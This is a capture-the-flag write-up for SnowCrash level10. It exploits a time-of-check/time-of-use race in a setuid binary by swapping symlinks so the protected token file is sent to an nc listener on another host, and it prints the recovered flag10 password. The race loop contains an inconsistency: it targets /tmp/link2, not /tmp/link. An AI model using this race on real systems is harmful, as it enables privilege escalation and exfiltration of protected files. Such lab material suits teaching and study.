Again with a binary and a token file.

This time we cannot read `token`.

```bash
level10@SnowCrash:~$ ls -ls
total 16
12 -rwsr-sr-x+ 1 flag10 level10 10817 Mar  5  2016 level10
 4 -rw-------  1 flag10 flag10     26 Mar  5  2016 token
level10@SnowCrash:~$ cat token
cat: token: Permission denied
```

Executing `level10`

```bash
level10@SnowCrash:~$ ./level10
./level10 file host
        sends file to host if you have access to it
```

Using gdb, we can see that the program uses `access` (way) before `open` in order to check that we have access.
The use of `accept` in this way is a classic TOCTOU (Time Of Check Time Of Use) vulnerability, which means that we can change the file between the check and the use. (check [here](https://en.wikipedia.org/wiki/Time-of-check_to_time-of-use))

So we'll try to bait the program by using a legit `ln`, break between both syscall, and then change the link to point to the token file before the `open` is executed.

```bash
level10@SnowCrash:~$ rm -rf /tmp/link; \
        touch /tmp/link; \
        chmod 777 /tmp/link; \
        gdb -ex "break *0x804874e" \
        -ex "run /tmp/link 10.12.240.162" \
        -ex "shell rm -rf /tmp/link" \
        -ex "shell ln -s /home/user/level10/token /tmp/link" \
        -ex "continue" \
        -ex "quit" \
        --batch ./level10
```

Sadly it cannot work because the kernel ignores the setuid bit when `ptrace`'ing, so the `token` file is still not readable.

Instead we're trying the brutforce method that consists of spamming the link changes while executing the binary

In one terminal, we run
`nc -lk 6969` waiting for input

In another we run
`for i in {0..100} ; do ln -sf /tmp/skibidi /tmp/link; ln -sf /home/user/level10/token /tmp/link2; done`

And in the last one
`for i in {0..100} ; do ./level10 /tmp/link 10.12.240.162; done`

Which gives us the following output in the `nc` one:

```
[...]
woupa2yuojeeaaed06riuj63c
.*( )*.
skibidi
.*( )*.
skibidi
.*( )*.
woupa2yuojeeaaed06riuj63c
.*( )*.
skibidi
.*( )*.
woupa2yuojeeaaed06riuj63c
.*( )*.
woupa2yuojeeaaed06riuj63c
[...]
```

`woupa2yuojeeaaed06riuj63c` being the password for `flag10`.

Boom.
